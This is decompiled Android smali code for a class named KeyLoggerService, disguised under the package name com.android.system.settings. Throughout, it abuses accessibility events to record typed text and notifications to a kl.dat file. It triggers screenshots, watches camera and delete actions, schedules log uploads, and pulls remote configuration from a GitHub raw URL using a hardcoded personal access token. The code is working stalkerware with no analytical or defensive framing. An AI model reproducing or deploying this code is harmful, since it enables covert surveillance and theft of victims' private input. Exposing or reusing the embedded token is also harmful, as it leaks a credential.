    invoke-virtual {p1, p2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_55
    throw p1
    :try_end_56
    .catch Ljava/io/IOException; {:try_start_52 .. :try_end_56} :catch_56

    :catch_56
    :goto_56
    return-void
.end method

.method private triggerSync(ZZ)V
    .registers 5

    .line 402
    new-instance v0, Landroidx/work/Data$Builder;

    invoke-direct {v0}, Landroidx/work/Data$Builder;-><init>()V

    const-string v1, "sync_kl"

    .line 403
    invoke-virtual {v0, v1, p1}, Landroidx/work/Data$Builder;->putBoolean(Ljava/lang/String;Z)Landroidx/work/Data$Builder;

    move-result-object p1

    const-string v0, "sync_nf"

    .line 404
    invoke-virtual {p1, v0, p2}, Landroidx/work/Data$Builder;->putBoolean(Ljava/lang/String;Z)Landroidx/work/Data$Builder;

    move-result-object p1

    .line 405
    invoke-virtual {p1}, Landroidx/work/Data$Builder;->build()Landroidx/work/Data;

    move-result-object p1

    .line 406
    new-instance p2, Landroidx/work/OneTimeWorkRequest$Builder;

    const-class v0, Lcom/android/system/settings/LogUploadWorker;

    invoke-direct {p2, v0}, Landroidx/work/OneTimeWorkRequest$Builder;-><init>(Ljava/lang/Class;)V

    .line 407
    invoke-virtual {p2, p1}, Landroidx/work/OneTimeWorkRequest$Builder;->setInputData(Landroidx/work/Data;)Landroidx/work/WorkRequest$Builder;

    move-result-object p1

    check-cast p1, Landroidx/work/OneTimeWorkRequest$Builder;

    .line 408
    invoke-virtual {p1}, Landroidx/work/OneTimeWorkRequest$Builder;->build()Landroidx/work/WorkRequest;

    move-result-object p1

    check-cast p1, Landroidx/work/OneTimeWorkRequest;

    .line 409
    invoke-static {p0}, Landroidx/work/WorkManager;->getInstance(Landroid/content/Context;)Landroidx/work/WorkManager;

    move-result-object p2

    invoke-virtual {p2, p1}, Landroidx/work/WorkManager;->enqueue(Landroidx/work/WorkRequest;)Landroidx/work/Operation;

    return-void
.end method


# virtual methods
.method public onAccessibilityEvent(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 6

    if-nez p1, :cond_3

    return-void

    .line 247
    :cond_3
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->sdf:Ljava/text/SimpleDateFormat;

    new-instance v1, Ljava/util/Date;

    invoke-direct {v1}, Ljava/util/Date;-><init>()V

    invoke-virtual {v0, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v0

    .line 248
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v1

    if-eqz v1, :cond_1d

    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v1

    invoke-interface {v1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v1

    goto :goto_1f

    :cond_1d
    const-string v1, ""

    .line 249
    :goto_1f
    invoke-direct {p0, v1}, Lcom/android/system/settings/KeyLoggerService;->getCore(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 251
    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-nez v3, :cond_4c

    invoke-direct {p0, v1}, Lcom/android/system/settings/KeyLoggerService;->isInp(Ljava/lang/String;)Z

    move-result v3

    if-nez v3, :cond_4c

    const-string v3, "android"

    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v3

    if-nez v3, :cond_4c

    .line 252
    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService;->lastCore:Ljava/lang/String;

    invoke-virtual {v2, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v3

    if-nez v3, :cond_4a

    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService;->lastCore:Ljava/lang/String;

    invoke-virtual {v3}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-nez v3, :cond_4a

    .line 253
    invoke-direct {p0, v0}, Lcom/android/system/settings/KeyLoggerService;->flush(Ljava/lang/String;)V

    .line 255
    :cond_4a
    iput-object v2, p0, Lcom/android/system/settings/KeyLoggerService;->lastCore:Ljava/lang/String;

    .line 258
    :cond_4c
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    move-result v2

    const/16 v3, 0x20

    if-ne v2, v3, :cond_5a

    .line 261
    invoke-direct {p0, v1}, Lcom/android/system/settings/KeyLoggerService;->checkCameraOpen(Ljava/lang/String;)V

    .line 262
    invoke-direct {p0, v1}, Lcom/android/system/settings/KeyLoggerService;->checkSamsungSsUI(Ljava/lang/String;)V

    :cond_5a
    const/16 v1, 0x40

    if-ne v2, v1, :cond_64

    .line 266
    invoke-direct {p0, p1, v0}, Lcom/android/system/settings/KeyLoggerService;->logNotification(Landroid/view/accessibility/AccessibilityEvent;Ljava/lang/String;)V

    .line 267
    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->checkScreenshotNotif(Landroid/view/accessibility/AccessibilityEvent;)V

    :cond_64
    const/16 v1, 0x10

    if-eq v2, v1, :cond_72

    const/16 v1, 0x8

    if-eq v2, v1, :cond_72

    if-eq v2, v3, :cond_72

    const/16 v1, 0x800

    if-ne v2, v1, :cond_75

    .line 274
    :cond_72
    invoke-direct {p0, p1, v0}, Lcom/android/system/settings/KeyLoggerService;->record(Landroid/view/accessibility/AccessibilityEvent;Ljava/lang/String;)V

    :cond_75
    const/4 v0, 0x1

    if-ne v2, v0, :cond_7e

    .line 278
    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->checkDeleteClick(Landroid/view/accessibility/AccessibilityEvent;)V

    .line 279
    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->checkShutterClick(Landroid/view/accessibility/AccessibilityEvent;)V

    :cond_7e
    return-void
.end method

.method public onCreate()V
    .registers 4

    .line 128
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onCreate()V

    .line 129
    invoke-virtual {p0}, Lcom/android/system/settings/KeyLoggerService;->getFilesDir()Ljava/io/File;

    move-result-object v0

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->logDir:Ljava/io/File;

    .line 131
    new-instance v0, Lcom/android/system/settings/KeyLoggerService$3;

    invoke-direct {v0, p0}, Lcom/android/system/settings/KeyLoggerService$3;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    invoke-static {v0}, Ljava/lang/Thread;->setDefaultUncaughtExceptionHandler(Ljava/lang/Thread$UncaughtExceptionHandler;)V

    .line 138
    new-instance v0, Landroid/content/IntentFilter;

    invoke-direct {v0}, Landroid/content/IntentFilter;-><init>()V

    .line 139
    const-string v1, "com.android.system.settings.TRIGGER_SS"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 140
    const-string v1, "android.intent.action.ACTION_POWER_CONNECTED"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 141
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x21

    if-lt v1, v2, :cond_2d

    .line 142
    iget-object v1, p0, Lcom/android/system/settings/KeyLoggerService;->receiver:Landroid/content/BroadcastReceiver;

    const/4 v2, 0x4

    invoke-static {p0, v1, v0, v2}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Lcom/android/system/settings/KeyLoggerService;Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;I)Landroid/content/Intent;

    goto :goto_32

    .line 144
    :cond_2d
    iget-object v1, p0, Lcom/android/system/settings/KeyLoggerService;->receiver:Landroid/content/BroadcastReceiver;

    invoke-virtual {p0, v1, v0}, Lcom/android/system/settings/KeyLoggerService;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;

    :goto_32
    return-void
.end method

.method public onDestroy()V
    .registers 3

    .line 547
    :try_start_0
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->receiver:Landroid/content/BroadcastReceiver;

    invoke-virtual {p0, v0}, Lcom/android/system/settings/KeyLoggerService;->unregisterReceiver(Landroid/content/BroadcastReceiver;)V
    :try_end_5
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_5} :catch_5

    .line 549
    :catch_5
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    iget-object v1, p0, Lcom/android/system/settings/KeyLoggerService;->clockTask:Ljava/lang/Runnable;

    invoke-virtual {v0, v1}, Landroid/os/Handler;->removeCallbacks(Ljava/lang/Runnable;)V

    .line 550
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->sdf:Ljava/text/SimpleDateFormat;

    new-instance v1, Ljava/util/Date;

    invoke-direct {v1}, Ljava/util/Date;-><init>()V

    invoke-virtual {v0, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v0

    invoke-direct {p0, v0}, Lcom/android/system/settings/KeyLoggerService;->flush(Ljava/lang/String;)V

    .line 551
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onDestroy()V

    return-void
.end method

.method public onInterrupt()V
    .registers 3

    .line 541
    const-string v0, "[EVENT] Service Interrupted"

    const-string v1, "kl.dat"

    invoke-direct {p0, v0, v1}, Lcom/android/system/settings/KeyLoggerService;->save(Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

.method protected onServiceConnected()V
    .registers 5

    .line 155
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onServiceConnected()V

    .line 156
    invoke-direct {p0}, Lcom/android/system/settings/KeyLoggerService;->fetchRemoteConfig()V

    .line 157
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    iget-object v1, p0, Lcom/android/system/settings/KeyLoggerService;->clockTask:Ljava/lang/Runnable;

    const-wide/16 v2, 0x3e8

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .registers 4

    const/4 p1, 0x1

    return p1
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass1 (com.android.system.settings.KeyLoggerService$1)
.class Lcom/android/system/settings/KeyLoggerService$1;
.super Landroid/content/BroadcastReceiver;
.source "KeyLoggerService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingClass;
    value = Lcom/android/system/settings/KeyLoggerService;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 77
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$1;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V

    return-void
.end method


# virtual methods
.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .registers 4

    .line 80
    invoke-virtual {p2}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object p1

    .line 81
    const-string p2, "com.android.system.settings.TRIGGER_SS"

    invoke-virtual {p2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_14

    .line 82
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService$1;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const-string p2, ""

    invoke-static {p1, p2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mcaptureScreenshot(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V

    goto :goto_34

    .line 83
    :cond_14
    const-string p2, "android.intent.action.ACTION_POWER_CONNECTED"

    invoke-virtual {p2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_34

    .line 84
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService$1;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const/4 p2, 0x1

    invoke-static {p1}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result v0

    invoke-static {p1, p2, v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mtriggerSync(Lcom/android/system/settings/KeyLoggerService;ZZ)V

    .line 85
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService$1;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {p1}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result p1

    if-eqz p1, :cond_34

    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService$1;->this$0:Lcom/android/system/settings/KeyLoggerService;

    const/4 p2, 0x0

    invoke-static {p1, p2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fputnfSyncPending(Lcom/android/system/settings/KeyLoggerService;Z)V

    :cond_34
    :goto_34
    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass2 (com.android.system.settings.KeyLoggerService$2)
.class Lcom/android/system/settings/KeyLoggerService$2;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingClass;
    value = Lcom/android/system/settings/KeyLoggerService;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 91
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 10

    .line 94
    invoke-static {}, Ljava/util/Calendar;->getInstance()Ljava/util/Calendar;

    move-result-object v0

    const/16 v1, 0xc

    .line 95
    invoke-virtual {v0, v1}, Ljava/util/Calendar;->get(I)I

    move-result v1

    const/16 v2, 0xb

    .line 96
    invoke-virtual {v0, v2}, Ljava/util/Calendar;->get(I)I

    move-result v0

    mul-int/lit8 v0, v0, 0x3c

    add-int/2addr v0, v1

    .line 98
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v1

    .line 100
    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetbatteryThreshold(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v3

    const/4 v4, 0x0

    const/4 v5, 0x1

    if-lez v3, :cond_3a

    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mgetBatteryLevel(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v3

    iget-object v6, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v6}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetbatteryThreshold(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v6

    if-ge v3, v6, :cond_3a

    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$misCharging(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result v3

    if-eqz v3, :cond_38

    goto :goto_3a

    :cond_38
    const/4 v3, 0x0

    goto :goto_3b

    :cond_3a
    :goto_3a
    const/4 v3, 0x1

    .line 102
    :goto_3b
    iget-object v6, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v6}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v6

    if-lez v6, :cond_52

    iget-object v6, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v6}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v6

    rem-int v6, v0, v6

    if-nez v6, :cond_52

    .line 103
    iget-object v6, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v6, v5}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fputnfSyncPending(Lcom/android/system/settings/KeyLoggerService;Z)V

    :cond_52
    if-eqz v3, :cond_8f

    .line 107
    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetklSyncIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v3

    if-lez v3, :cond_66

    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetklSyncIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v3

    rem-int/2addr v0, v3

    if-nez v0, :cond_66

    goto :goto_67

    :cond_66
    const/4 v5, 0x0

    .line 108
    :goto_67
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z

    move-result v0

    if-nez v5, :cond_71

    if-eqz v0, :cond_8f

    .line 111
    :cond_71
    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetsdf(Lcom/android/system/settings/KeyLoggerService;)Ljava/text/SimpleDateFormat;

    move-result-object v6

    new-instance v7, Ljava/util/Date;

    invoke-direct {v7}, Ljava/util/Date;-><init>()V

    invoke-virtual {v6, v7}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v6

    invoke-static {v3, v6}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mflush(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V

    .line 112
    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v3, v5, v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mtriggerSync(Lcom/android/system/settings/KeyLoggerService;ZZ)V

    if-eqz v0, :cond_8f

    .line 113
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0, v4}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fputnfSyncPending(Lcom/android/system/settings/KeyLoggerService;Z)V

    .line 117
    :cond_8f
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetconfigUpdateIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v0

    const-wide/32 v3, 0xea60

    if-lez v0, :cond_b9

    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetlastConfigUpdateMillis(Lcom/android/system/settings/KeyLoggerService;)J

    move-result-wide v5

    sub-long v5, v1, v5

    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgetconfigUpdateIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I

    move-result v0

    int-to-long v7, v0

    mul-long v7, v7, v3

    cmp-long v0, v5, v7

    if-ltz v0, :cond_b9

    .line 118
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mfetchRemoteConfig(Lcom/android/system/settings/KeyLoggerService;)V

    .line 119
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0, v1, v2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fputlastConfigUpdateMillis(Lcom/android/system/settings/KeyLoggerService;J)V

    .line 122
    :cond_b9
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService$2;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$fgethandler(Lcom/android/system/settings/KeyLoggerService;)Landroid/os/Handler;

    move-result-object v0

    invoke-virtual {v0, p0, v3, v4}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass3 (com.android.system.settings.KeyLoggerService$3)
.class Lcom/android/system/settings/KeyLoggerService$3;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Thread$UncaughtExceptionHandler;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->onCreate()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 131
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$3;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public uncaughtException(Ljava/lang/Thread;Ljava/lang/Throwable;)V
    .registers 5

    .line 134
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService$3;->this$0:Lcom/android/system/settings/KeyLoggerService;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "[CRASH] "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {v0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    const-string v0, "kl.dat"

    invoke-static {p1, p2, v0}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$msave(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass4 (com.android.system.settings.KeyLoggerService$4)
.class Lcom/android/system/settings/KeyLoggerService$4;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->fetchRemoteConfig()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 175
    iput-object p1, p0, Lcom/android/system/settings/KeyLoggerService$4;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 8

    const-string v0, "https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt?t="

    const/4 v1, 0x0

    .line 180
    :try_start_3
    new-instance v2, Ljava/net/URL;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    invoke-virtual {v3, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v2, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 181
    invoke-virtual {v2}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;
    :try_end_1e
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_1e} :catch_72
    .catchall {:try_start_3 .. :try_end_1e} :catchall_68

    .line 182
    :try_start_1e
    const-string v1, "Authorization"

    const-string v2, "token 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"

    invoke-virtual {v0, v1, v2}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 183
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I

    move-result v1

    const/16 v2, 0xc8

    if-ne v1, v2, :cond_5d

    .line 184
    new-instance v1, Ljava/io/BufferedReader;

    new-instance v2, Ljava/io/InputStreamReader;

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v3

    invoke-direct {v2, v3}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v1, v2}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 185
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 187
    :goto_40
    invoke-virtual {v1}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v3

    if-eqz v3, :cond_54

    .line 188
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "\n"

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 189
    iget-object v4, p0, Lcom/android/system/settings/KeyLoggerService$4;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-static {v4, v3}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$mparseConfigLine(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V

    goto :goto_40

    .line 191
    :cond_54
    iget-object v1, p0, Lcom/android/system/settings/KeyLoggerService$4;->this$0:Lcom/android/system/settings/KeyLoggerService;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v1, v2}, Lcom/android/system/settings/KeyLoggerService;->-$$Nest$msaveConfigCache(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V
    :try_end_5d
    .catch Ljava/lang/Exception; {:try_start_1e .. :try_end_5d} :catch_65
    .catchall {:try_start_1e .. :try_end_5d} :catchall_63

    :cond_5d
    if-eqz v0, :cond_78

    .line 195
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    goto :goto_78

    :catchall_63
    move-exception v1

    goto :goto_6c

    :catch_65
    nop

    move-object v1, v0

    goto :goto_73

    :catchall_68
    move-exception v0

    move-object v6, v1

    move-object v1, v0

    move-object v0, v6

    :goto_6c
    if-eqz v0, :cond_71

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 196
    :cond_71
    throw v1

    :catch_72
    nop

    :goto_73
    if-eqz v1, :cond_78

    .line 195
    invoke-virtual {v1}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_78
    :goto_78
    return-void
.end method

###### Class com.android.system.settings.KeyLoggerService.AnonymousClass5 (com.android.system.settings.KeyLoggerService$5)
.class Lcom/android/system/settings/KeyLoggerService$5;
.super Ljava/lang/Object;
.source "KeyLoggerService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/android/system/settings/KeyLoggerService;->checkCameraOpen(Ljava/lang/String;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/android/system/settings/KeyLoggerService;


# direct methods
.method constructor <init>(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 2
    .annotation system Ldalvik/annotation/MethodParameters;
        accessFlags = {
            0x8010
        }
        names = {
            null
        }
    .end annotation

    .line 289
